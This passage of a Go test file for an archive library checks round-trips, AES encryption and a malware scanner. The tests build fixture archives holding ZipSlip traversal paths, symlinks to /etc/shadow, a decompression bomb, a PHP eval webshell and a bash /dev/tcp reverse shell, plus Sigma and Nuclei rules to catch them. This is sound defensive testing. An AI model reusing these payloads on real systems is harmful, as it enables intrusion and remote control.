// SPDX-License-Identifier: MIT AND LicenseRef-MITNC-1.0
// Copyright (c) 2026 scriptk1d

package packvector_test

import (
	"bytes"
	"context"
	"crypto/sha256"
	"errors"
	"io"
	"io/fs"
	"math/rand/v2"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/scriptk1d/packvector/internal/charset"
	"github.com/scriptk1d/packvector/internal/cli"
	"github.com/scriptk1d/packvector/internal/engine"
	"github.com/scriptk1d/packvector/internal/security"
	"github.com/scriptk1d/packvector/pkg/codec"
	"github.com/scriptk1d/packvector/pkg/vfs"

	_ "github.com/scriptk1d/packvector/pkg/codec/brotli"
	_ "github.com/scriptk1d/packvector/pkg/codec/bzip2"
	_ "github.com/scriptk1d/packvector/pkg/codec/deflate"
	_ "github.com/scriptk1d/packvector/pkg/codec/gzip"
	_ "github.com/scriptk1d/packvector/pkg/codec/lz4"
	_ "github.com/scriptk1d/packvector/pkg/codec/pbzx"
	_ "github.com/scriptk1d/packvector/pkg/codec/s2"
	_ "github.com/scriptk1d/packvector/pkg/codec/xz"
	_ "github.com/scriptk1d/packvector/pkg/codec/zstd"

	_ "github.com/scriptk1d/packvector/pkg/format/ar"
	_ "github.com/scriptk1d/packvector/pkg/format/arj"
	_ "github.com/scriptk1d/packvector/pkg/format/cpio"
	_ "github.com/scriptk1d/packvector/pkg/format/deb"
	_ "github.com/scriptk1d/packvector/pkg/format/hfsplus"
	_ "github.com/scriptk1d/packvector/pkg/format/lzh"
	_ "github.com/scriptk1d/packvector/pkg/format/rar"
	_ "github.com/scriptk1d/packvector/pkg/format/rawstream"
	_ "github.com/scriptk1d/packvector/pkg/format/rpm"
	_ "github.com/scriptk1d/packvector/pkg/format/sevenz"
	_ "github.com/scriptk1d/packvector/pkg/format/tar"
	_ "github.com/scriptk1d/packvector/pkg/format/udf"
	_ "github.com/scriptk1d/packvector/pkg/format/zip"
)

func TestMultiFormatRoundTripsAndParallelExtraction(t *testing.T) {
	ctx := context.Background()
	tmp := t.TempDir()

	srcDir := filepath.Join(tmp, "project")
	if err := os.MkdirAll(filepath.Join(srcDir, "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	payloadA := bytes.Repeat([]byte("pure-Go high-speed archive engine\n"), 4000)
	payloadB := []byte("small configuration payload\nkey = 42\n")
	if err := os.WriteFile(filepath.Join(srcDir, "large.txt"), payloadA, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(srcDir, "sub", "config.toml"), payloadB, 0o600); err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		filename string
		codecID  string
	}{
		{"bundle.zip", "deflate"},
		{"bundle-zstd.zip", "zstd"},
		{"bundle.tar", ""},
		{"bundle.tar.zst", "zstd"},
		{"bundle.tar.gz", "gzip"},
		{"bundle.tar.xz", "xz"},
		{"bundle.tar.lz4", "lz4"},
		{"bundle.tar.bz2", "bzip2"},
		{"bundle.tar.br", "brotli"},
		{"bundle.tar.s2", "s2"},
		{"bundle.cpio.zst", "zstd"},
	}

	for _, tc := range cases {
		t.Run(tc.filename, func(t *testing.T) {
			arcPath := filepath.Join(tmp, tc.filename)
			_, err := engine.ExecutePack(ctx, engine.PackJob{
				OutputPath: arcPath,
				Inputs:     []string{srcDir},
				WriteOpts: vfs.WriteOptions{
					CodecID: tc.codecID,
					Level:   3,
				},
			})
			if err != nil {
				t.Fatalf("pack %s: %v", tc.filename, err)
			}

			sess := engine.NewSession()
			defer sess.Close()
			if err := sess.OpenRootFile(ctx, arcPath, nil); err != nil {
				t.Fatalf("open %s: %v", tc.filename, err)
			}

			outDir := filepath.Join(tmp, "out_"+tc.filename)
			res, err := sess.ExtractActive(ctx, outDir, true, nil, security.RootWriterOptions{})
			if err != nil {
				t.Fatalf("extract %s: %v", tc.filename, err)
			}
			// Source already had single top-level directory "project", so SmartRoot must NOT double-nest.
			if res.WrappedInSub {
				t.Fatalf("expected SmartRoot WrappedInSub=false for single-root archive %s", tc.filename)
			}

			gotA, err := os.ReadFile(filepath.Join(outDir, "project", "large.txt"))
			if err != nil || !bytes.Equal(gotA, payloadA) {
				t.Fatalf("mismatch on large.txt for %s (err=%v)", tc.filename, err)
			}
			gotB, err := os.ReadFile(filepath.Join(outDir, "project", "sub", "config.toml"))
			if err != nil || !bytes.Equal(gotB, payloadB) {
				t.Fatalf("mismatch on sub/config.toml for %s (err=%v)", tc.filename, err)
			}
		})
	}
}

func TestWinZipAE2AES256EncryptionTamperAndWrongPassword(t *testing.T) {
	ctx := context.Background()
	tmp := t.TempDir()

	secretData := bytes.Repeat([]byte("TOP-SECRET-AFDX-FIRMWARE-PAYLOAD-2026\n"), 512)
	srcFile := filepath.Join(tmp, "firmware.bin")
	if err := os.WriteFile(srcFile, secretData, 0o644); err != nil {
		t.Fatal(err)
	}

	encZip := filepath.Join(tmp, "encrypted.zip")
	_, err := engine.ExecutePack(ctx, engine.PackJob{
		OutputPath: encZip,
		Inputs:     []string{srcFile},
		WriteOpts: vfs.WriteOptions{
			CodecID:    "zstd",
			Level:      5,
			Encryption: vfs.EncryptAES256,
			Password:   []byte("correct-horse-battery"),
		},
	})
	if err != nil {
		t.Fatalf("pack encrypted zip: %v", err)
	}

	// 1. Missing password must return ErrPasswordRequired.
	sessNoPwd := engine.NewSession()
	defer sessNoPwd.Close()
	if err := sessNoPwd.OpenRootFile(ctx, encZip, nil); err != nil {
		t.Fatalf("central directory of WinZip AES should open without password: %v", err)
	}
	if _, _, _, err := sessNoPwd.ReadEntryPreview(ctx, 0); !errors.Is(err, vfs.ErrPasswordRequired) {
		t.Fatalf("expected ErrPasswordRequired without password, got %v", err)
	}

	// 2. Wrong password must fail fast via PWV / HMAC check with ErrInvalidPassword.
	sessWrong := engine.NewSession()
	defer sessWrong.Close()
	if err := sessWrong.OpenRootFile(ctx, encZip, vfs.StaticPassword("wrong-secret")); err != nil {
		t.Fatal(err)
	}
	if _, _, _, err := sessWrong.ReadEntryPreview(ctx, 0); !errors.Is(err, vfs.ErrInvalidPassword) {
		t.Fatalf("expected ErrInvalidPassword on bad password, got %v", err)
	}

	// 3. Correct password decrypts and verifies HMAC-SHA1-80 cleanly.
	sessOK := engine.NewSession()
	defer sessOK.Close()
	if err := sessOK.OpenRootFile(ctx, encZip, vfs.StaticPassword("correct-horse-battery")); err != nil {
		t.Fatal(err)
	}
	outDir := filepath.Join(tmp, "dec_ok")
	if _, err := sessOK.ExtractActive(ctx, outDir, false, nil, security.RootWriterOptions{}); err != nil {
		t.Fatalf("extract encrypted zip: %v", err)
	}
	got, err := os.ReadFile(filepath.Join(outDir, "firmware.bin"))
	if err != nil || !bytes.Equal(got, secretData) {
		t.Fatalf("decrypted payload mismatch (err=%v)", err)
	}

	// 4. Flipping 1 bit inside ciphertext must trip HMAC-SHA1-80 authentication and delete partial output.
	rawZip, err := os.ReadFile(encZip)
	if err != nil {
		t.Fatal(err)
	}
	// Flip a byte inside the encrypted body (past local header + 16B salt + 2B PWV).
	rawZip[110] ^= 0xFF
	tamperedZip := filepath.Join(tmp, "tampered.zip")
	if err := os.WriteFile(tamperedZip, rawZip, 0o644); err != nil {
		t.Fatal(err)
	}

	sessTamper := engine.NewSession()
	defer sessTamper.Close()
	if err := sessTamper.OpenRootFile(ctx, tamperedZip, vfs.StaticPassword("correct-horse-battery")); err != nil {
		t.Fatal(err)
	}
	tamperOut := filepath.Join(tmp, "dec_tamper")
	if _, err := sessTamper.ExtractActive(ctx, tamperOut, false, nil, security.RootWriterOptions{}); err == nil {
		t.Fatal("expected HMAC authentication error on tampered ciphertext, got nil")
	}
	if _, statErr := os.Stat(filepath.Join(tamperOut, "firmware.bin")); !errors.Is(statErr, fs.ErrNotExist) {
		t.Fatalf("expected corrupted partial file to be removed from disk, stat err=%v", statErr)
	}
}

func TestOpenRootZipSlipSymlinkEscapeReadOnlyDirsAndBombBreaker(t *testing.T) {
	ctx := context.Background()
	tmp := t.TempDir()

	// Build a synthetic malicious tar archive containing ZipSlip, escaping symlink, and read-only parent directory.
	var maliciousTar bytes.Buffer
	tw, err := vfs.DefaultRegistry.Create(ctx, "tar", &maliciousTar, vfs.WriteOptions{})
	if err != nil {
		t.Fatal(err)
	}
	fixedTime := time.Date(2024, 5, 10, 12, 0, 0, 0, time.UTC)

	addEntry := func(p string, mode fs.FileMode, link string, data []byte) {
		ew, cErr := tw.CreateEntry(ctx, vfs.EntryHeader{
			Path:             p,
			LinkTarget:       link,
			UncompressedSize: int64(len(data)),
			ModTime:          fixedTime,
			Mode:             mode,
		})
		if cErr != nil {
			t.Fatal(cErr)
		}
		if len(data) > 0 {
			_, _ = ew.Write(data)
		}
		if err := ew.Close(); err != nil {
			t.Fatal(err)
		}
	}

	addEntry("../../escaped_outside.txt", 0o644, "", []byte("pwned"))
	addEntry("evil_abs_link", fs.ModeSymlink|0o777, "/etc/passwd", nil)
	addEntry("sub/evil_rel_link", fs.ModeSymlink|0o777, "../../../etc/shadow", nil)
	addEntry("readonly_dir/", fs.ModeDir|0o555, "", nil)
	addEntry("readonly_dir/legit.txt", 0o644, "", []byte("safe payload"))
	addEntry("readonly_dir/safe_link", fs.ModeSymlink|0o777, "legit.txt", nil)
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}

	sess := engine.NewSession()
	defer sess.Close()
	if err := sess.OpenRootMemory(ctx, "malicious.tar", maliciousTar.Bytes(), nil); err != nil {
		t.Fatal(err)
	}
	frame, _, _, _ := sess.ActiveLayerSnapshot()
	if frame.Audit.Level != security.RiskBlocked || frame.Audit.TraversalCount == 0 || frame.Audit.LinkEscapeCount < 2 {
		t.Fatalf("expected static pre-flight scanner to flag ZipSlip and symlink escapes: %+v", frame.Audit)
	}

	// Non-strict extraction neutralizes threats while safely extracting read-only dir + legitimate child + safe symlink.
	extractRoot := filepath.Join(tmp, "sandbox", "dest")
	res, err := sess.ExtractActive(ctx, extractRoot, false, nil, security.RootWriterOptions{
		StrictThreats: false,
	})
	if err != nil {
		t.Fatalf("safe non-strict extraction failed: %v", err)
	}
	if res.SkippedThreats < 3 {
		t.Fatalf("expected >= 3 blocked threats, got %d", res.SkippedThreats)
	}
	if _, err := os.Stat(filepath.Join(tmp, "escaped_outside.txt")); !errors.Is(err, fs.ErrNotExist) {
		t.Fatal("ZipSlip file escaped outside target root!")
	}
	gotSafe, err := os.ReadFile(filepath.Join(extractRoot, "readonly_dir", "safe_link"))
	if err != nil || string(gotSafe) != "safe payload" {
		t.Fatalf("expected valid intra-root symlink to resolve to safe payload, got %q (err=%v)", gotSafe, err)
	}
	dirInfo, err := os.Stat(filepath.Join(extractRoot, "readonly_dir"))
	if err != nil {
		t.Fatal(err)
	}
	if !dirInfo.ModTime().Equal(fixedTime) {
		t.Fatalf("expected bottom-up mtime restoration (%v), got %v", fixedTime, dirInfo.ModTime())
	}
	// Restore writable dir perm so t.TempDir cleanup succeeds cleanly.
	_ = os.Chmod(filepath.Join(extractRoot, "readonly_dir"), 0o755)

	// Decompression bomb test: 24 MiB of highly-compressible zeroes compressed with Zstd,
	// extracted under a strict 10 MiB quota must trip ErrBombQuota immediately.
	var bombZip bytes.Buffer
	zw, err := vfs.DefaultRegistry.Create(ctx, "zip", &bombZip, vfs.WriteOptions{CodecID: "zstd", Level: 5})
	if err != nil {
		t.Fatal(err)
	}
	ew, err := zw.CreateEntry(ctx, vfs.EntryHeader{
		Path:             "zero_bomb.bin",
		UncompressedSize: 24 << 20,
		Mode:             0o644,
	})
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.Copy(ew, io.LimitReader(zeroReader{}, 24<<20))
	_ = ew.Close()
	_ = zw.Close()

	bombSess := engine.NewSession()
	defer bombSess.Close()
	if err := bombSess.OpenRootMemory(ctx, "bomb.zip", bombZip.Bytes(), nil); err != nil {
		t.Fatal(err)
	}
	_, err = bombSess.ExtractActive(ctx, filepath.Join(tmp, "bomb_out"), false, nil, security.RootWriterOptions{
		MaxTotalBytes: 8 << 20,
	})
	if !errors.Is(err, security.ErrBombQuota) {
		t.Fatalf("expected ErrBombQuota circuit breaker, got %v", err)
	}
}

type zeroReader struct{}

func (zeroReader) Read(p []byte) (int, error) {
	clear(p)
	return len(p), nil
}

func TestDebianPackageAndLegacyGB18030CharsetHealer(t *testing.T) {
	ctx := context.Background()

	// 1. Verify GB18030 raw bytes ("\xd6\xd0\xce\xc4\xb2\xe2\xca\xd4.txt") auto-detect and decode without disk I/O.
	gbkRaw := []byte{0xd6, 0xd0, 0xce, 0xc4, 0xb2, 0xe2, 0xca, 0xd4, '.', 't', 'x', 't'}
	expectedUTF8 := "\xe4\xb8\xad\xe6\x96\x87\xe6\xb5\x8b\xe8\xaf\x95.txt"

	entries := []vfs.Entry{
		{ID: 0, RawName: gbkRaw, Path: string(gbkRaw)},
	}
	resolved, changed := charset.ApplyEntries(entries, charset.EncodingAuto)
	if resolved != charset.EncodingGB18030 || changed != 1 || entries[0].Path != expectedUTF8 {
		t.Fatalf("expected GB18030 auto-decode to UTF-8, got enc=%s changed=%d path=%x",
			resolved, changed, []byte(entries[0].Path))
	}

	// 2. Build a synthetic Debian .deb package (ar container with debian-binary + control.tar.gz + data.tar.zst).
	var ctrlTar, dataTar, debBuf bytes.Buffer
	ctrlBody := []byte("Package: packvector\nVersion: 0.1\n")
	cw, err := vfs.DefaultRegistry.Create(ctx, "tar", &ctrlTar, vfs.WriteOptions{CodecID: "gzip", Level: 3})
	if err != nil {
		t.Fatal(err)
	}
	cew, err := cw.CreateEntry(ctx, vfs.EntryHeader{Path: "control", UncompressedSize: int64(len(ctrlBody)), Mode: 0o644})
	if err != nil {
		t.Fatal(err)
	}
	_, _ = cew.Write(ctrlBody)
	if err := cew.Close(); err != nil {
		t.Fatal(err)
	}
	if err := cw.Close(); err != nil {
		t.Fatal(err)
	}

	dataBody := []byte("#!/bin/sh\n")
	dw, err := vfs.DefaultRegistry.Create(ctx, "tar", &dataTar, vfs.WriteOptions{CodecID: "zstd", Level: 3})
	if err != nil {
		t.Fatal(err)
	}
	dew, err := dw.CreateEntry(ctx, vfs.EntryHeader{Path: "usr/bin/packvector", UncompressedSize: int64(len(dataBody)), Mode: 0o755})
	if err != nil {
		t.Fatal(err)
	}
	_, _ = dew.Write(dataBody)
	if err := dew.Close(); err != nil {
		t.Fatal(err)
	}
	if err := dw.Close(); err != nil {
		t.Fatal(err)
	}

	arW, err := vfs.DefaultRegistry.Create(ctx, "ar", &debBuf, vfs.WriteOptions{})
	if err != nil {
		t.Fatal(err)
	}
	writeAr := func(name string, b []byte) {
		w, _ := arW.CreateEntry(ctx, vfs.EntryHeader{Path: name, UncompressedSize: int64(len(b)), Mode: 0o644})
		_, _ = w.Write(b)
		_ = w.Close()
	}
	writeAr("debian-binary", []byte("2.0\n"))
	writeAr("control.tar.gz", ctrlTar.Bytes())
	writeAr("data.tar.zst", dataTar.Bytes())
	_ = arW.Close()

	debSess := engine.NewSession()
	defer debSess.Close()
	if err := debSess.OpenRootMemory(ctx, "packvector_0.1_amd64.deb", debBuf.Bytes(), nil); err != nil {
		t.Fatalf("open .deb: %v", err)
	}
	frame, caps, _, _ := debSess.ActiveLayerSnapshot()
	if caps.FormatID != "deb" || len(frame.Entries) != 2 {
		t.Fatalf("expected deb format with 2 merged entries, got caps=%+v entries=%+v", caps, frame.Entries)
	}

	// 3. Headless CLI end-to-end verification.
	tmp := t.TempDir()
	debFile := filepath.Join(tmp, "packvector_0.1_amd64.deb")
	_ = os.WriteFile(debFile, debBuf.Bytes(), 0o644)

	var out, errOut bytes.Buffer
	if code := cli.Run(ctx, []string{"ls", debFile}, &out, &errOut); code != 0 {
		t.Fatalf("cli ls failed (%d): %s", code, errOut.String())
	}
	if !strings.Contains(out.String(), "DEBIAN/control") || !strings.Contains(out.String(), "usr/bin/packvector") {
		t.Fatalf("unexpected cli ls output:\n%s", out.String())
	}
}

func TestYAMLMalwareEngineSigmaNucleiAndLargeLazyTree(t *testing.T) {
	ctx := context.Background()

	// 1. Verify built-in YAML malware rules + Sigma YAML + Nuclei File YAML compatibility.
	eng := security.NewRuleEngine()

	sigmaRule := []byte(`
title: Suspicious Cron Dropper Script
id: sigma-cron-dropper-01
level: high
description: Detects suspicious cron shell payloads
detection:
  selection:
    TargetFilename|endswith: '.cron.sh'
    Contents|contains: 'chmod +x /tmp/'
  filter:
    TargetFilename|contains: 'benign_vendor/'
  condition: selection and not filter
`)
	if n, err := eng.LoadYAMLBytes(sigmaRule, "sigma_cron.yml"); err != nil || n != 1 {
		t.Fatalf("load Sigma YAML rule failed: n=%d err=%v", n, err)
	}

	nucleiRule := []byte(`
id: nuclei-embedded-shellcode-marker
info:
  name: Embedded Malware Beacon Config
  severity: critical
  tags: malware,c2
file:
  - extensions:
      - dat
    matchers-condition: and
    matchers:
      - type: binary
        binary:
          - "DEADBEEFCAFE"
      - type: word
        words:
          - "C2_BEACON_URL="
`)
	if n, err := eng.LoadYAMLBytes(nucleiRule, "nuclei_c2.yaml"); err != nil || n != 1 {
		t.Fatalf("load Nuclei YAML template failed: n=%d err=%v", n, err)
	}

	var malZip bytes.Buffer
	zw, err := vfs.DefaultRegistry.Create(ctx, "zip", &malZip, vfs.WriteOptions{CodecID: "zstd", Level: 3})
	if err != nil {
		t.Fatal(err)
	}
	putFile := func(name string, body []byte) {
		ew, cErr := zw.CreateEntry(ctx, vfs.EntryHeader{
			Path:             name,
			UncompressedSize: int64(len(body)),
			Mode:             0o644,
		})
		if cErr != nil {
			t.Fatal(cErr)
		}
		_, _ = ew.Write(body)
		if err := ew.Close(); err != nil {
			t.Fatal(err)
		}
	}

	// Built-in metadata rule hits: double extension + persistence path
	putFile("invoice_2026.pdf.exe", []byte("stub"))
	putFile("root/.ssh/authorized_keys", []byte("ssh-ed25519 AAAA... attacker@c2"))
	// Built-in payload rule hits: PE MZ header inside .jpg + PHP webshell + reverse shell
	putFile("avatar.jpg", []byte{'M', 'Z', 0x90, 0x00, 0x03, 0x00, 0x00, 0x00})
	putFile("upload/shell.php", []byte("<?php eval(base64_decode($_POST['cmd'])); ?>"))
	putFile("deploy/init.sh", []byte("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.9/4444 0>&1\n"))
	// Sigma rule hit (and filtered negative test)
	putFile("jobs/persist.cron.sh", []byte("#!/bin/sh\nchmod +x /tmp/dropper && /tmp/dropper\n"))
	putFile("benign_vendor/safe.cron.sh", []byte("chmod +x /tmp/legit"))
	// Nuclei binary + word rule hit
	putFile("config/payload.dat", append([]byte{0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE}, []byte("C2_BEACON_URL=https://evil.invalid")...))

	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}

	ar, err := vfs.DefaultRegistry.Open(ctx, bytes.NewReader(malZip.Bytes()), vfs.OpenOptions{
		Name: "suspect.zip",
		Size: int64(malZip.Len()),
	})
	if err != nil {
		t.Fatal(err)
	}
	defer ar.Close()

	metaRep := security.ScanEntriesWithEngine(ar.Entries(), 200.0, eng)
	if metaRep.Level != security.RiskBlocked || metaRep.RuleHitCount < 2 {
		t.Fatalf("expected metadata YAML rules to flag double-extension and authorized_keys: %+v", metaRep)
	}

	streamRes, err := security.AuditStreamWithRules(ctx, ar, eng, nil, 0, nil)
	if err != nil {
		t.Fatalf("AuditStreamWithRules failed: %v", err)
	}
	foundRules := make(map[string]bool)
	for _, iss := range streamRes.Issues {
		foundRules[iss.RuleID] = true
		if strings.Contains(iss.Path, "benign_vendor/") {
			t.Fatalf("Sigma filter exclusion failed, falsely flagged %s", iss.Path)
		}
	}
	for _, expectedID := range []string{"PV-MAL-002", "PV-MAL-004", "PV-MAL-006", "sigma-cron-dropper-01", "nuclei-embedded-shellcode-marker"} {
		if !foundRules[expectedID] {
			t.Errorf("expected streaming YAML scanner to trigger rule %q, got hits=%v", expectedID, foundRules)
		}
	}

	// 2. Large archive lazy-collapsed directory tree performance invariant (12,000 entries across deep folders).
	var largeTar bytes.Buffer
	tw, err := vfs.DefaultRegistry.Create(ctx, "tar", &largeTar, vfs.WriteOptions{})
	if err != nil {
		t.Fatal(err)
	}
	for top := 0; top < 6; top++ {
		for sub := 0; sub < 50; sub++ {
			for f := 0; f < 40; f++ {
				p := filepath.ToSlash(filepath.Join(
					"module_"+string(rune('a'+top)),
					"pkg_"+strings.Repeat("x", 2)+fmtTokens(sub),
					"deep",
					"file_"+fmtTokens(f)+".go",
				))
				ew, _ := tw.CreateEntry(ctx, vfs.EntryHeader{Path: p, Mode: 0o644})
				_ = ew.Close()
			}
		}
	}
	_ = tw.Close()

	largeSess := engine.NewSession()
	defer largeSess.Close()
	if err := largeSess.OpenRootMemory(ctx, "monorepo.tar", largeTar.Bytes(), nil); err != nil {
		t.Fatalf("mount 12k-entry archive: %v", err)
	}
	// Default collapsed state {"": true} must ONLY return root + 6 top-level folders (7 rows total), NOT 600+ deep folders!
	visible := largeSess.VisibleDirectoryNodes(map[string]bool{"": true})
	if len(visible) != 7 {
		t.Fatalf("expected collapsed tree to expose only 7 rows (root + 6 top dirs), got %d", len(visible))
	}
	rootRows := largeSess.QueryRows("", "")
	if len(rootRows) != 6 {
		t.Fatalf("expected O(1) root QueryRows to return 6 top directories, got %d", len(rootRows))
	}

	// 3. Verify OpenRootFileWithProgress emits live progress updates and supports instant cancellation.
	tmpFile := filepath.Join(t.TempDir(), "monorepo.tar")
	if err := os.WriteFile(tmpFile, largeTar.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	progSess := engine.NewSession()
	defer progSess.Close()
	var stages []string
	var maxEntriesSeen int
	if err := progSess.OpenRootFileWithProgress(ctx, tmpFile, nil, func(p engine.LoadProgress) {
		stages = append(stages, p.Stage)
		if p.EntriesFound > maxEntriesSeen {
			maxEntriesSeen = p.EntriesFound
		}
	}); err != nil {
		t.Fatalf("OpenRootFileWithProgress failed: %v", err)
	}
	if len(stages) < 3 || maxEntriesSeen != 12000 {
		t.Fatalf("expected multi-stage progress reaching 12000 entries, got stages=%d maxEntries=%d", len(stages), maxEntriesSeen)
	}

	cancelCtx, cancel := context.WithCancel(ctx)
	cancel()
	if err := progSess.OpenRootFileWithProgress(cancelCtx, tmpFile, nil, nil); !errors.Is(err, context.Canceled) {
		t.Fatalf("expected canceled context to abort OpenRootFileWithProgress immediately, got %v", err)
	}
}

func fmtTokens(n int) string {
	return string([]byte{'0' + byte((n/10)%10), '0' + byte(n%10)})
}

func TestParallelXZBlockIndexDecompressionAndEarlyClose(t *testing.T) {
	sc, ok := codec.Get("xz")
	if !ok {
		t.Fatal("xz codec not registered")
	}
	raCodec, ok := sc.(codec.RandomAccessStreamCodec)
	if !ok {
		t.Fatal("xz codec must implement RandomAccessStreamCodec")
	}

	// Build a 9 MiB realistic semi-compressible payload spanning multiple parallel XZ blocks.
	rng := rand.New(rand.NewPCG(7, 13))
	raw := make([]byte, 9<<20)
	for i := 0; i < len(raw); i += 64 {
		v := byte('A' + (i/64+rng.IntN(5))%26)
		for j := 0; j < 64 && i+j < len(raw); j++ {
			if j%11 == 0 {
				raw[i+j] = byte(rng.IntN(256))
			} else {
				raw[i+j] = v
			}
		}
	}
	wantSum := sha256.Sum256(raw)

	// 1. PackVector multi-stream XZ (level 2 fast & level 5 BinaryTree) -> parallel NewReaderAt parity + early Close().
	for _, lvl := range []int{2, 5} {
		var buf bytes.Buffer
		w, err := sc.NewWriter(&buf, codec.Options{Level: lvl, Concurrency: 4})
		if err != nil {
			t.Fatalf("xz NewWriter level %d: %v", lvl, err)
		}
		if _, err := w.Write(raw); err != nil {
			t.Fatalf("xz Write level %d: %v", lvl, err)
		}
		if err := w.Close(); err != nil {
			t.Fatalf("xz Close level %d: %v", lvl, err)
		}

		compBytes := buf.Bytes()
		rc, err := raCodec.NewReaderAt(bytes.NewReader(compBytes), int64(len(compBytes)), 4)
		if err != nil {
			t.Fatalf("xz NewReaderAt level %d: %v", lvl, err)
		}
		got, err := io.ReadAll(rc)
		_ = rc.Close()
		if err != nil {
			t.Fatalf("xz parallel ReadAll level %d: %v", lvl, err)
		}
		if sha256.Sum256(got) != wantSum {
			t.Fatalf("xz parallel round-trip checksum mismatch at level %d (len=%d want=%d)", lvl, len(got), len(raw))
		}

		// Verify early Close() after reading only 4 KiB exits cleanly with zero deadlock.
		earlyRC, err := raCodec.NewReaderAt(bytes.NewReader(compBytes), int64(len(compBytes)), 4)
		if err != nil {
			t.Fatal(err)
		}
		var head [4096]byte
		if _, err := io.ReadFull(earlyRC, head[:]); err != nil {
			t.Fatalf("xz early read: %v", err)
		}
		if !bytes.Equal(head[:], raw[:4096]) {
			t.Fatal("xz early head bytes mismatch")
		}
		if err := earlyRC.Close(); err != nil {
			t.Fatalf("xz early Close: %v", err)
		}
	}

	// 2. Cross-verify single-stream multi-block XZ created by system `xz -T0 --block-size=2M` if available.
	if xzBin, err := exec.LookPath("xz"); err == nil {
		cmd := exec.Command(xzBin, "-T0", "-3", "--block-size=2M", "-c")
		cmd.Stdin = bytes.NewReader(raw)
		multiBlockXZ, err := cmd.Output()
		if err != nil {
			t.Fatalf("system xz -T0 failed: %v", err)
		}
		rc, err := raCodec.NewReaderAt(bytes.NewReader(multiBlockXZ), int64(len(multiBlockXZ)), 4)
		if err != nil {
			t.Fatalf("parallel decode system multi-block xz: %v", err)
		}
		got, err := io.ReadAll(rc)
		_ = rc.Close()
		if err != nil {
			t.Fatalf("read system multi-block xz: %v", err)
		}
		if sha256.Sum256(got) != wantSum {
			t.Fatalf("system multi-block xz checksum mismatch (got %d bytes, want %d)", len(got), len(raw))
		}
	}
}

func TestSinglePassDirectExtractSmartRootMergeAndZipSlip(t *testing.T) {
	ctx := t.Context()
	tmp := t.TempDir()

	// Build both single-root and scattered-root inputs.
	singleSrc := filepath.Join(tmp, "app_root")
	if err := os.MkdirAll(filepath.Join(singleSrc, "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	payload1 := bytes.Repeat([]byte("single-pass-direct-extract-payload\n"), 500)
	payload2 := []byte("scattered file beta\n")
	if err := os.WriteFile(filepath.Join(singleSrc, "bin", "tool.txt"), payload1, 0o644); err != nil {
		t.Fatal(err)
	}

	scatterA := filepath.Join(tmp, "alpha.txt")
	scatterB := filepath.Join(tmp, "beta.txt")
	if err := os.WriteFile(scatterA, payload1, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(scatterB, payload2, 0o644); err != nil {
		t.Fatal(err)
	}

	for _, ext := range []string{".tar.zst", ".tar.gz", ".tar.xz", ".cpio.zst"} {
		t.Run("single_root"+ext, func(t *testing.T) {
			arc := filepath.Join(tmp, "single"+ext)
			if _, err := engine.ExecutePack(ctx, engine.PackJob{
				OutputPath: arc,
				Inputs:     []string{singleSrc},
				WriteOpts:  vfs.WriteOptions{Level: 3},
			}); err != nil {
				t.Fatalf("pack %s: %v", ext, err)
			}

			outDir := filepath.Join(tmp, "out_single_"+strings.TrimPrefix(ext, "."))
			tel := engine.NewTelemetry()
			res, err := engine.ExecuteDirectFileExtract(ctx, arc, engine.DirectExtractJob{
				BaseDestDir: outDir,
				UseSmartDir: true,
				Telemetry:   tel,
				WriterOpts:  security.RootWriterOptions{FastOverwrite: true},
			})
			if err != nil {
				t.Fatalf("direct extract %s: %v", ext, err)
			}
			if res.WrappedInSub {
				t.Fatalf("expected single-root %s not to wrap in subdir", ext)
			}
			got, err := os.ReadFile(filepath.Join(outDir, "app_root", "bin", "tool.txt"))
			if err != nil || !bytes.Equal(got, payload1) {
				t.Fatalf("single-root %s content mismatch (err=%v)", ext, err)
			}

			// Extract a second time into the same destination to exercise mergeMoveDirectoryContents cleanly.
			res2, err := engine.ExecuteDirectFileExtract(ctx, arc, engine.DirectExtractJob{
				BaseDestDir: outDir,
				UseSmartDir: true,
				WriterOpts:  security.RootWriterOptions{FastOverwrite: true},
			})
			if err != nil || res2.WrappedInSub {
				t.Fatalf("second direct extract merge %s failed: %+v err=%v", ext, res2, err)
			}
		})

		t.Run("scattered_root"+ext, func(t *testing.T) {
			arc := filepath.Join(tmp, "scattered"+ext)
			if _, err := engine.ExecutePack(ctx, engine.PackJob{
				OutputPath: arc,
				Inputs:     []string{scatterA, scatterB},
				WriteOpts:  vfs.WriteOptions{Level: 3},
			}); err != nil {
				t.Fatalf("pack scattered %s: %v", ext, err)
			}

			outDir := filepath.Join(tmp, "out_scat_"+strings.TrimPrefix(ext, "."))
			res, err := engine.ExecuteDirectFileExtract(ctx, arc, engine.DirectExtractJob{
				BaseDestDir: outDir,
				UseSmartDir: true,
				WriterOpts:  security.RootWriterOptions{FastOverwrite: true},
			})
			if err != nil {
				t.Fatalf("direct extract scattered %s: %v", ext, err)
			}
			if !res.WrappedInSub || filepath.Base(res.FinalDestDir) != "scattered" {
				t.Fatalf("expected scattered %s wrapped into 'scattered', got %+v", ext, res)
			}
			gotB, err := os.ReadFile(filepath.Join(res.FinalDestDir, "beta.txt"))
			if err != nil || !bytes.Equal(gotB, payload2) {
				t.Fatalf("scattered %s beta.txt mismatch (err=%v)", ext, err)
			}
		})
	}

	// Verify ZipSlip traversal inside a compressed .tar.zst is blocked during single-pass extraction.
	malArc := filepath.Join(tmp, "malicious.tar.zst")
	f, err := os.Create(malArc)
	if err != nil {
		t.Fatal(err)
	}
	aw, err := vfs.DefaultRegistry.Create(ctx, "tar", f, vfs.WriteOptions{CodecID: "zstd", Level: 3})
	if err != nil {
		t.Fatal(err)
	}
	ew1, _ := aw.CreateEntry(ctx, vfs.EntryHeader{Path: "../../escape.txt", UncompressedSize: 4, Mode: 0o644})
	_, _ = ew1.Write([]byte("evil"))
	_ = ew1.Close()
